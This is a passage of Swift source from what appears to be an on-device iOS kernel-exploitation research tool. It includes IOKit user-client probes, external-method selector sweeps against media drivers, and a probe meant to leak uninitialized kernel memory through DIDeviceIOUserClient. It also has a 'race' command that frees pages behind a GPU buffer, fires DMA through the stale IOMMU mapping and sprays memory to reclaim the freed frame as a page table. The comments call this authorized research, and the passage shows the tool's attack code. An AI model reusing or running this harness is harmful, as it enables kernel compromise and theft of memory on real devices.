            return "aveuc: IOKit symbols missing\n"
        }
        let rootFn = unsafeBitCast(pRoot, to: (@convention(c) (UInt32) -> UInt32).self)
        let iterFn = unsafeBitCast(pIter, to: (@convention(c)
            (UInt32, UnsafePointer<CChar>, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let nextFn = unsafeBitCast(pNext, to: (@convention(c) (UInt32) -> UInt32).self)
        let classFn = unsafeBitCast(pClass, to: (@convention(c)
            (UInt32, UnsafeMutablePointer<CChar>?) -> Int32).self)
        let openFn = unsafeBitCast(pOpen, to: (@convention(c)
            (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let closeFn = unsafeBitCast(pClose, to: (@convention(c) (UInt32) -> Int32).self)
        let relFn = unsafeBitCast(pRel, to: (@convention(c) (UInt32) -> Int32).self)
        let structFn = unsafeBitCast(pStruct, to: (@convention(c)
            (UInt32, UInt32, UnsafeRawPointer?, Int,
             UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32).self)
        let task = pTask.assumingMemoryBound(to: UInt32.self).pointee
        let root = rootFn(0)
        guard root != 0 else { return "aveuc: registry root failed\n" }
        defer { _ = relFn(root) }
        var iter: UInt32 = 0
        let itrRC = "IOService".withCString { iterFn(root, $0, 0x1, &iter) }
        guard itrRC == 0, iter != 0 else {
            return String(format: "aveuc: iterator failed 0x%08x\n", UInt32(bitPattern: itrRC))
        }
        defer { _ = relFn(iter) }

        let shapes: [(Int, Int)] = [
            (1896, 56), (40, 32), (56, 32),
            (48, 32), (48, 32), (48, 32), (48, 32), (48, 32),
            (48, 32), (48, 32), (48, 32), (48, 32), (48, 32)
        ]
        var out = ["aveuc: exact AppleAVE2Driver registry-node/type sweep"]
        var nodes = 0
        var matches = 0
        while true {
            let node = nextFn(iter)
            if node == 0 { break }
            nodes += 1
            var buf = [CChar](repeating: 0, count: 128)
            let classRC = buf.withUnsafeMutableBufferPointer {
                classFn(node, $0.baseAddress)
            }
            let name = classRC == 0 ? String(cString: buf) : "?"
            guard name == "AppleAVE2Driver" else { _ = relFn(node); continue }
            matches += 1
            for type in 0..<8 {
                var conn: UInt32 = 0
                let open = openFn(node, task, UInt32(type), &conn)
                out.append(String(format: "  node=%d type=%u open=0x%08x conn=0x%x",
                                  matches, type, UInt32(bitPattern: open), conn))
                guard open == 0, conn != 0 else { continue }
                for (sel, shape) in shapes.enumerated() {
                    var input = [UInt8](repeating: 0, count: shape.0)
                    var output = [UInt8](repeating: 0xCC, count: max(shape.1, 1))
                    var outSize = shape.1
                    let call = input.withUnsafeBytes { src -> Int32 in
                        output.withUnsafeMutableBytes { dst -> Int32 in
                            structFn(conn, UInt32(sel), src.baseAddress!, shape.0,
                                     dst.baseAddress!, &outSize)
                        }
                    }
                    out.append(String(format: "    s%u in=%d out=%d -> 0x%08x",
                                      sel, shape.0, outSize, UInt32(bitPattern: call)))
                }
                _ = closeFn(conn)
            }
            _ = relFn(node)
        }
        out.append("  registry_nodes=\(nodes) matching_nodes=\(matches)")
        return out.joined(separator: "\n") + "\n"
    }

    private func cmdProbe(args: [String]) -> String {
        var sweep = false
        var methods = false
        var mjpeg = false
        var dcpwire = false
        var names = args
        if let i = names.firstIndex(of: "-types") {
            sweep = true
            names.remove(at: i)
        }
        if let i = names.firstIndex(of: "-methods") {
            methods = true
            names.remove(at: i)
        }
        if let i = names.firstIndex(of: "-mjpeg") {
            methods = true
            mjpeg = true
            names.remove(at: i)
            // probe -mjpeg [TYPE] — a bare numeric arg is the type, not the name
            if let t = names.first, UInt32(t) != nil {
                names[0] = "AppleJPEGDriver"
                if names.count == 1 { names.append(t) }
            }
        }
        if let i = names.firstIndex(of: "-dcpwire") {
            dcpwire = true
            names.remove(at: i)
        }
        var surfoext = false
        if let i = names.firstIndex(of: "-surfoext") {
            surfoext = true
            names.remove(at: i)
        }
        var didevice = false
        var dideviceType: UInt32 = 0
        if let i = names.firstIndex(of: "-didevice") {
            didevice = true
            names.remove(at: i)
            // optional trailing type arg, e.g. probe -didevice 1
            if let t = names.first, let tv = UInt32(t) {
                dideviceType = tv
                names.remove(at: names.startIndex)
            }
        }
        // `probe NAME TYPE` — the help documents a trailing TYPE (hex or
        // decimal), but only the `-didevice`/`-mjpeg` branches ever parsed it,
        // so `probe H1xANELoadBalancer 1` silently opened type 0, reported
        // kIOReturnUnsupported, and treated "1" as a second service name. That
        // is how a reachable type-1 client (H1xANELoadBalancer, AGX) came to
        // look "gated" on a type-0-only probe. Honour the trailing type on the
        // plain path here; `-methods`/`-mjpeg`/`-types` keep their own parsing.
        var probeType: UInt32? = nil
        if !sweep && !methods && !mjpeg && !didevice,
           names.count > 1, let t = UInt32(names[names.count - 1]) {
            probeType = t
            names.removeLast()
        }
        let candidates = names.isEmpty ? [
            "AppleT8110DART",        // class of every §3.1 dart-* instance
            "AGXAccelerator",        // sgx — the 27.2 negative-control stack
            "AppleAVD",              // dart-avd: VideoToolbox decode sessions
            "H11ANEIn",              // dart-ane  (correct name; "AppleANE" = wrong)
            "AppleJPEGDriver",       // dart-jpeg0/1
            "AppleH13CamIn",         // dart-isp  (correct name; "AppleISP" = wrong)
            "IOMobileFramebuffer",   // dart-dcp
            "AppleUSBHostController" // dart-usb — the §3.1 PRIMARY candidate
        ] : names
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "probe: dlopen IOKit failed (errno \(errno))\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_") else {
            return "probe: IOKit symbols missing via dlsym\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c)
            (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to: (@convention(c)
            (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c)
            (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c)
            (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        /// signed kern_return → unsigned 32-bit hex + common IOKit names
        /// (two's-complement decode, e.g. -0x1ffffd3e → 0xe00002c2).
        func kern(_ k: Int32) -> String {
            let u = UInt32(bitPattern: k)
            switch u {
            case 0: return "0x0(success)"
            case 0xE00002C0: return "0xe00002c0(NoDevice)"
            case 0xE00002C1: return "0xe00002c1(NotPrivileged)"
            case 0xE00002C2: return "0xe00002c2(BadArgument)"
            case 0xE00002C6: return "0xe00002c6(StillOpen)"
            case 0xE00002C7: return "0xe00002c7(Unsupported)"
            default: return "0x" + String(u, radix: 16)
            }
        }
        if dcpwire {
            // Probe whether IOSurface backing pages are wired (like Metal noCopy)
            // or can be freed via madvise(MADV_DONTNEED).  Calls via dlopen so
            // SSHServer.swift needs no IOSurface import.
            guard let fwk = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY)
            else { return "probe -dcpwire: dlopen IOSurface failed\n" }
            typealias CreateFn = @convention(c) (CFDictionary) -> UnsafeMutableRawPointer?
            typealias LockFn   = @convention(c) (UnsafeMutableRawPointer, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32
            typealias BaseAddrFn = @convention(c) (UnsafeMutableRawPointer) -> UnsafeMutableRawPointer
            typealias AllocSizeFn = @convention(c) (UnsafeMutableRawPointer) -> Int
            guard let pCreate   = dlsym(fwk, "IOSurfaceCreate"),
                  let pLock     = dlsym(fwk, "IOSurfaceLock"),
                  let pUnlock   = dlsym(fwk, "IOSurfaceUnlock"),
                  let pBase     = dlsym(fwk, "IOSurfaceGetBaseAddress"),
                  let pAllocSz  = dlsym(fwk, "IOSurfaceGetAllocSize")
            else { return "probe -dcpwire: dlsym IOSurface symbols missing\n" }
            let createFn  = unsafeBitCast(pCreate,  to: CreateFn.self)
            let lockFn    = unsafeBitCast(pLock,    to: LockFn.self)
            let unlockFn  = unsafeBitCast(pUnlock,  to: LockFn.self)
            let baseFn    = unsafeBitCast(pBase,    to: BaseAddrFn.self)
            let allocSzFn = unsafeBitCast(pAllocSz, to: AllocSizeFn.self)
            let pageSize = 0x4000
            let allocSz  = pageSize * 4
            let props: NSDictionary = [
                "IOSurfaceWidth":          256,
                "IOSurfaceHeight":         1,
                "IOSurfaceBytesPerElement": 4,
                "IOSurfaceAllocSize":      allocSz,
            ]
            guard let surf = createFn(props as CFDictionary) else {
                return "probe -dcpwire: IOSurfaceCreate failed\n"
            }
            _ = lockFn(surf, 0, nil)
            let base = baseFn(surf)
            let sz   = allocSzFn(surf)
            let sentinel: UInt32 = 0xABCDABCD
            for i in stride(from: 0, to: sz, by: 4) {
                (base + i).storeBytes(of: sentinel, as: UInt32.self)
            }
            _ = unlockFn(surf, 0, nil)
            _ = lockFn(surf, 0, nil)
            let va = UInt(bitPattern: base)
            let aligned = va & ~(UInt(pageSize) - 1)
            let madv_rc = madvise(UnsafeMutableRawPointer(bitPattern: aligned)!, sz, 4)
            let readBack = (base).load(as: UInt32.self)
            _ = unlockFn(surf, 0, nil)
            let wired = (readBack == sentinel)
            return String(format: "probe -dcpwire: madvise_rc=%d readBack=0x%08x " +
                          "wiring=%@ surfSz=%d\n",
                          madv_rc, readBack,
                          wired ? "WIRED(madvise-noop)" : "FREE(madvise-worked)", sz)
        }
        if surfoext {
            // Test whether an IOSurface created with kIOSurfaceMemoryRegion
            // (external anon-mmap backing) has its pages wired by IOSurface or
            // whether they remain non-wired (freeable via MADV_FREE_REUSABLE).
            // If pages are NOT wired, external-memory IOSurface + scaler shadow
            // cache gives us a §4B formation path without JPEG ent patches.
            guard let fwk = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY)
            else { return "probe -surfoext: dlopen IOSurface failed\n" }
            typealias CreateFn   = @convention(c) (CFDictionary) -> UnsafeMutableRawPointer?
            typealias LockFn     = @convention(c) (UnsafeMutableRawPointer, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32
            typealias BaseAddrFn = @convention(c) (UnsafeMutableRawPointer) -> UnsafeMutableRawPointer
            guard let pCreate = dlsym(fwk, "IOSurfaceCreate"),
                  let pLock   = dlsym(fwk, "IOSurfaceLock"),
                  let pUnlock = dlsym(fwk, "IOSurfaceUnlock"),
                  let pBase   = dlsym(fwk, "IOSurfaceGetBaseAddress")
            else { return "probe -surfoext: dlsym IOSurface symbols missing\n" }
            let createFn = unsafeBitCast(pCreate, to: CreateFn.self)
            let lockFn   = unsafeBitCast(pLock,   to: LockFn.self)
            let unlockFn = unsafeBitCast(pUnlock, to: LockFn.self)
            let baseFn   = unsafeBitCast(pBase,   to: BaseAddrFn.self)
            let pageSize = 0x4000
            let mmapSz   = pageSize * 4  // 64 KB anon mmap
            // Allocate anon mmap (plain userspace memory, not IOSurface-owned)
            let mmapPtr = mmap(nil, mmapSz, PROT_READ|PROT_WRITE,
                               MAP_ANON|MAP_PRIVATE, -1, 0)
            guard mmapPtr != MAP_FAILED else {
                return "probe -surfoext: mmap failed errno=\(errno)\n"
            }
            defer { munmap(mmapPtr, mmapSz) }
            let sentinel: UInt32 = 0xBEEFCAFE
            (mmapPtr!).storeBytes(of: sentinel, as: UInt32.self)
            // Create IOSurface with kIOSurfaceMemoryRegion = our mmap VA
            let mmapInt = Int(bitPattern: mmapPtr)
            let props: NSDictionary = [
                "IOSurfaceWidth":           256,
                "IOSurfaceHeight":          1,
                "IOSurfaceBytesPerElement": 4,
                "IOSurfaceAllocSize":       mmapSz,
                "IOSurfaceMemoryRegion":    mmapInt,
            ]
            guard let surf = createFn(props as CFDictionary) else {
                // kIOSurfaceMemoryRegion may not be supported on this iOS version
                return "probe -surfoext: IOSurfaceCreate(MemoryRegion) returned NULL " +
                       "(kIOSurfaceMemoryRegion unsupported or addr not page-aligned)\n"
            }
            // Note: surf leaks (same pattern as dcpwire — probe-only, no leak concern)
            _ = lockFn(surf, 0, nil)
            let surfBase = baseFn(surf)
            let surfSentinel = surfBase.load(as: UInt32.self)
            _ = unlockFn(surf, 0, nil)
            // MADV_FREE_REUSABLE on the anon mmap backing
            let madv_rc = madvise(mmapPtr, mmapSz, MADV_FREE_REUSABLE)
            // CPU readback through the original mmap pointer
            let readBack = mmapPtr!.load(as: UInt32.self)
            // Also read through IOSurface base (same physical pages if not copied)
            _ = lockFn(surf, 0, nil)
            let surfReadBack = surfBase.load(as: UInt32.self)
            _ = unlockFn(surf, 0, nil)
            let wired = (readBack == sentinel)
            return String(format: "probe -surfoext: mmapSentinel=0x%08x " +
                          "surfSentinel=0x%08x madv_rc=%d " +
                          "mmapReadBack=0x%08x surfReadBack=0x%08x " +
                          "wiring=%@ mmapSz=%d\n",
                          sentinel, surfSentinel, madv_rc,
                          readBack, surfReadBack,
                          wired ? "WIRED(madvise-noop)" : "FREE(madvise-worked)",
                          mmapSz)
        }
        if didevice {
            // F1 candidate: DIDeviceIOUserClient / AppleDiskImageDevice
            // Dispatch table @ KC 0xfffffff007d685a8 [O]; sel[6]: 1 scalar in,
            // 0xc58 struct out — copies 3160 bytes from device_obj+0x9c+counter*0xc58
            // to userspace with no dst-zeroing on the copy path [O].
            // Service: AppleDiskImageDevice (provider for DIDeviceIOUserClient).
            // May be absent on a stock device without a mounted disk image.
            let diSvc = "AppleDiskImageDevice"
            guard let dict = ioMatch(diSvc) else {
                return "probe -didevice: IOServiceMatching(\"\(diSvc)\") returned NULL\n"
            }
            let svc = ioGet(0, dict)
            var out = ["probe -didevice: svc=0x\(String(svc, radix: 16)) " +
                       "(0=no AppleDiskImageDevice instance present on this device)"]
            guard svc != 0 else {
                out.append("  → DIDeviceIOUserClient unreachable (no disk image mounted)")
                out.append("  → to test: mount a disk image first, then re-run probe -didevice")
                return out.joined(separator: "\n") + "\n"
            }
            // Type sweep 0–7 to find the working connection type
            guard let fSM = dlsym(kit, "IOConnectCallStructMethod"),
                  let fCM = dlsym(kit, "IOConnectCallMethod") else {
                return out.joined(separator: "\n") + "\nprobe -didevice: IOConnectCall* missing\n"
            }
            let structM = unsafeBitCast(fSM, to: (@convention(c)
                (UInt32, UInt32, UnsafeRawPointer?, Int,
                 UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32).self)
            let callM = unsafeBitCast(fCM, to: (@convention(c)
                (UInt32, UInt32,
                 UnsafePointer<UInt64>?, UInt32, UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?,
                 UnsafeRawPointer?, Int, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32).self)
            if dideviceType == 0 {
                out.append("  type sweep 0-7:")
                for t: UInt32 in 0..<8 {
                    var conn2: UInt32 = 0
                    let ko = ioOpen(svc, task, t, &conn2)
                    out.append(String(format: "    type %u: 0x%08x %@",
                                      t, UInt32(bitPattern: ko), conn2 != 0 ? "(conn=0x\(String(conn2, radix: 16)))" : ""))
                    if ko == 0 && conn2 != 0 { _ = ioClose(conn2) }
                }
                return out.joined(separator: "\n") + "\n"
            }
            // Open at specified type and attempt sel[6] readback
            var conn: UInt32 = 0
            let ko = ioOpen(svc, task, dideviceType, &conn)
            out.append(String(format: "  open type %u: 0x%08x conn=0x%x", dideviceType, UInt32(bitPattern: ko), conn))
            guard ko == 0, conn != 0 else { return out.joined(separator: "\n") + "\n" }
            defer { _ = ioClose(conn) }
            // sel[6]: inScalar=[counter], outStruct=0xc58 (3160 bytes)
            // Try counters 0-15; device_count>counter triggers the copy path
            for counter: UInt64 in 0..<16 {
                var inScalar = counter
                var outBuf = [UInt8](repeating: 0xCC, count: 0xc58) // 0xCC fill = detect uninitialized
                var outSize = 0xc58
                var outScCnt: UInt32 = 0
                var outSc = UInt64(0)
                let kr = callM(conn, 6,
                               &inScalar, 1, &outSc, &outScCnt,
                               nil, 0, &outBuf, &outSize)
                let nonCC = outBuf.filter { $0 != 0xCC }.count
                let nonZero = outBuf.filter { $0 != 0 && $0 != 0xCC }.count
                let firstNZ = outBuf.firstIndex(where: { $0 != 0 }) ?? -1
                out.append(String(format:
                    "  sel[6] counter=%llu: kr=0x%08x outSize=%d nonCC=%d nonZero=%d firstNZ=0x%x",
                    counter, UInt32(bitPattern: kr), outSize, nonCC, nonZero, firstNZ))
                // If we got actual data back (kr=0 and non-zero bytes), show first 64 bytes hex
                if kr == 0 && nonZero > 0 {
                    let preview = outBuf.prefix(64).map { String(format: "%02x", $0) }.joined(separator: " ")
                    out.append("    first 64B: \(preview)")
                    // Heuristic: if first non-zero byte is at an aligned offset, likely a struct field
                    if firstNZ % 8 == 0 {
                        let val64 = outBuf.withUnsafeBytes { $0.load(fromByteOffset: firstNZ, as: UInt64.self) }
                        out.append(String(format: "    [+0x%03x] u64=0x%016llx", firstNZ, val64))
                    }
                    break  // found live data, stop looping
                }
            }
            return out.joined(separator: "\n") + "\n"
        }
        if methods {
            // §3.1(c) increment: external-method selector sweep.
            // -mjpeg: exact per-selector shapes decoded from the static
            // IOExternalMethodDispatch2022 table @ kernel 0xfffffff007e2f7f8
            // (reports/jpeg_userclient_audit_24A446.md): 10 selectors, all
            // struct-based; sel8/9 gated on the poweron entitlement bool.
            guard let fScalar = dlsym(kit, "IOConnectCallScalarMethod"),
                  let fStruct = dlsym(kit, "IOConnectCallStructMethod") else {
                return "probe -methods: IOConnectCall* symbols missing via dlsym\n"
            }
            let scalar = unsafeBitCast(fScalar, to: (@convention(c)
                (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                 UnsafeMutablePointer<UInt64>?, UnsafeMutablePointer<UInt32>?) -> Int32).self)
            let structM = unsafeBitCast(fStruct, to: (@convention(c)
                (UInt32, UInt32, UnsafeRawPointer?, Int,
                 UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32).self)
            let target = names.isEmpty ? "AppleJPEGDriver" : names[0]
            let connType: UInt32 = names.count > 1 ? UInt32(names[1]) ?? 0 : 0
            var out = ["probe -methods — \(target) type \(connType): external-method sweep 0..<40"]
            guard let dict = ioMatch(target) else { return out.joined(separator: "\n") + "\n" }
            let svc = ioGet(0, dict) // consumes the +1 matching dict
            guard svc != 0 else {
                out.append("  svc=0 (no instance matched)")
                return out.joined(separator: "\n") + "\n"
            }
            var conn: UInt32 = 0
            let k = ioOpen(svc, task, connType, &conn)
            guard k == 0, conn != 0 else {
                out.append("  open t\(connType)=\(kern(k))")
                return out.joined(separator: "\n") + "\n"
            }
            if mjpeg {
                // Exact-shape dispatch against the 10-entry
                // IOExternalMethodDispatch2022 table (kernel 0xfffffff007e2f7f8):
                //   sel0,2,9: no args;  sel1,3: struct 88 in/88 out;
                //   sel4,5: 4096/4096;  sel6,7: 3488/3488 (async-capable);
                //   sel8: 4-byte struct in, no out.  sel8/9 additionally
                //   require the poweron entitlement (uc+0x108 bool).
                // Handlers tail-call into AppleJPEGDriver on this+0xe0;
                // delegate unset => 0xe00002bc (NotOpen).
                let shapes: [(sel: UInt32, stIn: Int, stOut: Int)] = [
                    (0, 0, 0), (1, 88, 88), (2, 0, 0), (3, 88, 88),
                    (4, 4096, 4096), (5, 4096, 4096), (6, 3488, 3488),
                    (7, 3488, 3488), (8, 4, 0), (9, 0, 0)
                ]
                out.append("probe -mjpeg — \(target) type \(connType): exact shapes from dispatch2022 table")
                for sh in shapes {
                    if sh.stIn == 0 && sh.stOut == 0 {
                        var oCnt: UInt32 = 0
                        let ks = scalar(conn, sh.sel, nil, 0, nil, &oCnt)
                        out.append(String(format: "  s%u ()            -> 0x%08x", sh.sel, UInt32(bitPattern: ks)))
                    } else {
                        let inBuf = [UInt8](repeating: 0, count: sh.stIn)
                        var outBuf = [UInt8](repeating: 0, count: max(sh.stOut, 1))
                        var outSize = sh.stOut
                        let kt: Int32
                        if sh.stOut > 0 {
                            kt = structM(conn, sh.sel, inBuf, sh.stIn, &outBuf, &outSize)
                        } else {
                            kt = structM(conn, sh.sel, inBuf, sh.stIn, nil, nil)
                        }
                        out.append(String(format: "  s%u (%d/%d)      -> 0x%08x", sh.sel, sh.stIn, sh.stOut, UInt32(bitPattern: kt)))
                    }
                }
                // Power-on sequence: s8(val=1) to wake hardware, then retry s1/s3 for lock.
                // s8 4-byte input: write UInt32(1) = power-on request.
                out.append("--- power-on sequence ---")
                var pow: UInt32 = 1
                let kpow = withUnsafeBytes(of: &pow) { ptr -> Int32 in
                    structM(conn, 8, ptr.baseAddress!, 4, nil, nil)
                }
                out.append(String(format: "  s8 poweron(1)   -> 0x%08x", UInt32(bitPattern: kpow)))
                // retry s1 and s3 after power-on
                for sh in [(UInt32(1), 88, 88), (UInt32(3), 88, 88)] {
                    let inBuf = [UInt8](repeating: 0, count: sh.1)
                    var outBuf = [UInt8](repeating: 0, count: sh.2)
                    var outSize = sh.2
                    let kr = structM(conn, sh.0, inBuf, sh.1, &outBuf, &outSize)
                    out.append(String(format: "  s%u (%d/%d) post -> 0x%08x", sh.0, sh.1, sh.2, UInt32(bitPattern: kr)))
                }
                _ = ioClose(conn)
                return out.joined(separator: "\n") + "\n"
            }
            out.append("  svc=0x\(String(svc, radix: 16)) open t\(connType)=\(kern(k)) conn=0x\(String(conn, radix: 16))")
            var scalarMap: [String] = []
            var structMap: [String] = []
            // The count/size checks are exact at the MIG layer, so a single
            // shape can't discriminate. Matrix: scalar counts 0..8, struct
            // sizes 32..1024 — per selector, report the FIRST shape that
            // gets past BadArgument (and all distinct codes seen).
            let scalarCounts: [UInt32] = [0, 1, 2, 3, 4, 6, 8]
            let structSizes: [Int] = [32, 64, 96, 128, 160, 192, 256, 320, 384, 512, 768, 1024]
            for sel: UInt32 in 0..<40 {
                var found: [String] = []
                var codes = Set<UInt32>()
                for n in scalarCounts {
                    var inp = [UInt64](repeating: 0, count: Int(n))
                    var o = [UInt64](repeating: 0, count: 4)
                    var oCnt: UInt32 = 4
                    let ks = scalar(conn, sel, &inp, n, &o, &oCnt)
                    codes.insert(UInt32(bitPattern: ks))
                    if UInt32(bitPattern: ks) != 0xE00002C2 {
                        found.append("scalar n\(n) -> \(kern(ks)) outCnt=\(oCnt)")
                    }
                }
                for sz in structSizes {
                    var inBuf = [UInt8](repeating: 0, count: sz)
                    var outBuf = [UInt8](repeating: 0, count: sz)
                    var outSize = sz
                    let kt = structM(conn, sel, &inBuf, sz, &outBuf, &outSize)
                    codes.insert(UInt32(bitPattern: kt))
                    if UInt32(bitPattern: kt) != 0xE00002C2 {
                        found.append("struct \(sz) -> \(kern(kt)) outSize=\(outSize)")
                    }
                }
                if found.isEmpty {
                    scalarMap.append("s\(sel): all-BadArgument")
                } else {
                    scalarMap.append("s\(sel): " + found.joined(separator: "; "))
                }
                structMap.append("s\(sel) codes: " +
                    codes.map { "0x" + String($0, radix: 16) }.sorted().joined(separator: ","))
            }
            _ = ioClose(conn)
            out.append("(per selector: first shape past BadArgument, else all-BadArgument)")
            out += scalarMap
            return out.joined(separator: "\n") + "\n"
        }
        var lines = [sweep
            ? "probe — open-type sweep 0-7 from this container (task 0x" +
              String(task, radix: 16) + "; 0x0(success) names the real client type)"
            : "probe — IOKit reachability from this container (task 0x" +
              String(task, radix: 16) + ", open type \(probeType.map(String.init) ?? "0"), 0x0 = success)"]
        // Pad to the longest candidate. A fixed 24 truncated the displayed name
        // (AppleUSB20XHCILightningPort printed as AppleUSB20XHCILightningP); the
        // match itself always used the full name.
        let nameWidth = max(24, candidates.map { $0.count }.max() ?? 24)
        for name in candidates {
            let pad = name.padding(toLength: nameWidth, withPad: " ", startingAt: 0)
            guard let dict = ioMatch(name) else {
                lines.append("  \(pad) matching-dict failed")
                continue
            }
            let svc = ioGet(0, dict) // consumes the +1 matching dict
            guard svc != 0 else {
                lines.append("  \(pad) svc=0 (no instance matched)")
                continue
            }
            if sweep {
                var tokens: [String] = []
                for t: UInt32 in 0..<8 {
                    var conn: UInt32 = 0
                    let k = ioOpen(svc, task, t, &conn)
                    if k == 0 && conn != 0 { _ = ioClose(conn) }
                    tokens.append("t\(t)=\(kern(k))")
                }
                lines.append("  \(pad) svc=0x\(String(svc, radix: 16)) " +
                             tokens.joined(separator: " "))
            } else {
                var conn: UInt32 = 0
                let kopen = ioOpen(svc, task, probeType ?? 0, &conn)
                var closeTxt = "n/a"
                if conn != 0 {
                    closeTxt = "0x" + String(ioClose(conn), radix: 16)
                }
                lines.append("  \(pad) svc=0x\(String(svc, radix: 16)) " +
                             "open=\(kern(kopen)) close=\(closeTxt)")
            }
        }
        lines.append("(read-only: matched services were only opened and closed)")
        return lines.joined(separator: "\n") + "\n"
    }

    /// §4C/§6 — first authorized device swing at the race: run the
    /// §4C/§6 campaign — real DMA clients only; preflight failure aborts
    /// (no AppDmaClient stub that reports hardware_measurement: false).
    private func cmdRace(args: [String]) -> String {
        let iterations = args.first.flatMap { Int($0) } ?? 6
        let rounds = args.dropFirst().first.flatMap { Int($0) } ?? 2
        var mode = args.dropFirst(2).first ?? "classic"
        let mtlModes = ["metal", "pressure", "pressureios", "noCopy", "noCopyDrain", "maphold", "iosurface"]
        let dcpModes = ["dcp", "dcp-register"]
        let scalerModes = ["scaler", "iosurfacc"]
        let allModes = ["classic", "purgeable", "volatile", "poolflush", "pref",
                        "metal", "pressure", "pressureios", "noCopy", "noCopyDrain", "maphold", "iosurface",
                        "dcp", "dcp-register", "scaler", "iosurfacc"]
        if !allModes.contains(mode) { mode = "noCopy" }
        // Optional numeric levers: `race IT RD MODE [BUFFER_PAGES] [SPRAY_ZONES]`
        let opts = Array(args.dropFirst(3))
        let widePages = opts.first.flatMap { Int($0) } ?? 0
        let sprayZones = opts.dropFirst().first.flatMap { Int($0) } ?? 0
        var lines = ["race — §4C/§6 campaign on-device " +
                     "(iterations \(iterations), rounds \(rounds), mode \(mode))"]
        lines.append("  trace file: \(RaceTrace.path())")
        if mode == "noCopy" {
            lines.append("  ⚠️ noCopy = the §4B munmap arm: freeGroom() munmaps the pages")
            lines.append("     backing the bytesNoCopy buffer (the release the arm always")
            lines.append("     intended — MADV_DONTNEED was a silent no-op that released")
            lines.append("     nothing [O madvprobe 2026-10-28]), then the GPU fires through")
            lines.append("     the surviving dart-sgx mapping. The CPU post-fire diagnostic of")
            lines.append("     src is skipped by construction (its pages are gone).")
        }
        let client: DmaClient
        do {
        if scalerModes.contains(mode) {
            let sc = IOSurfaceAcceleratorClient()
            try sc.preflight()
            let probeTag = Data(Core.canaryPrefix) + Data(repeating: 0, count: 4)
            let ph = try sc.capture(tag: probeTag)
            try sc.freeGroom(ph)
            _ = try sc.fireRead(ph)
            sc.flush()
            client = sc
            lines.append("  fire path: dart-scaler/IOSurfaceAccelerator — " +
                         "preflight OK (shadow-cache TTL ~2 s window)")
        } else if dcpModes.contains(mode) {
            let dcp = DCPDisplayClient()
            dcp.formationMode = "register"
            let probeTag = Data(Core.canaryPrefix) + Data(repeating: 0, count: 4)
            let probeHandle = try dcp.capture(tag: probeTag)
            try dcp.freeGroom(probeHandle)
            _ = try dcp.fireRead(probeHandle)
            dcp.flush()
            client = dcp
            lines.append("  fire path: iomobilefb-dcp — preflight OK (vsync TLBI window)")
        } else if mtlModes.contains(mode) {
            let mtl = MTLBlitClient()
            if mode == "pressure" {
                mtl.formationMode = "pressure"
                mtl.bufferLen = Core.pageSize * 8
                mtl.churnPasses = 16
                mtl.pressureMB = 0
            } else if mode == "pressureios" {
                mtl.formationMode = "pressureios"
                mtl.churnPasses = 16
                mtl.pressureMB = 0
            } else if mode == "noCopyDrain" {
                mtl.formationMode = "noCopyDrain"
                mtl.churnPasses = 8
                if widePages > 0 { mtl.bufferLen = widePages * Core.pageSize }
                if sprayZones > 0 {
                    mtl.churnSprays = min(sprayZones, MTLBlitClient.maxSprayZones)
                }
                lines.append("  noCopyDrain: free-list pre-hold then munmap+spray " +
                             "(see docs/NEXT_DEVICE_SESSION.md H1)")
            } else if mode == "noCopy" {
                mtl.formationMode = "noCopy"
                mtl.churnPasses = 8
                // Widening the noCopy buffer multiplies the number of candidate
                // frames the device has a stale mapping to, and the spray width
                // sets P(the freed frame comes back as a PT page). Both are
                // evidence levers, not magic: the run reports what was found.
                if widePages > 0 { mtl.bufferLen = widePages * Core.pageSize }
                // Measured on 2026-10-28: the sparse-VA spray (one 8MB zone each)
                // reaches 882 zones (~7 GB) before the user address space is
                // exhausted, and the next allocation traps in Foundation. Clamp
                // below that: widening this lever further needs a free-list
                // draining strategy, not more VA reservation.
                if sprayZones > 0 {
                    mtl.churnSprays = min(sprayZones, MTLBlitClient.maxSprayZones)
                    if sprayZones > MTLBlitClient.maxSprayZones {
                        lines.append("  (spray clamped \(sprayZones) → " +
                                     "\(MTLBlitClient.maxSprayZones): user VA ceiling " +
                                     "measured at ~882 zones x 8MB)")
                    }
                }
                lines.append("  noCopy settings: \(mtl.bufferLen / Core.pageSize) candidate " +
                             "frame(s), churnSprays=\(mtl.churnSprays)")
            } else if mode == "maphold" {
                mtl.formationMode = "maphold"
                mtl.churnPasses = 4; mtl.churnPages = 64
            } else if mode == "iosurface" {
                mtl.formationMode = "iosurface"
                mtl.churnPasses = 8
            } else if mode == "metal" {
                mtl.formationMode = "mtl"
            }
            let probeTag = Data(Core.canaryPrefix) + Data(repeating: 0, count: 4)
            RaceTrace.trace("preflight begin mode=\(mtl.formationMode)")
            try mtl.capture(tag: probeTag)
            RaceTrace.trace("capture ok")
            try mtl.freeGroom(CoreHandle(tag: probeTag, snapshot: Data()))
            RaceTrace.trace("freeGroom ok")
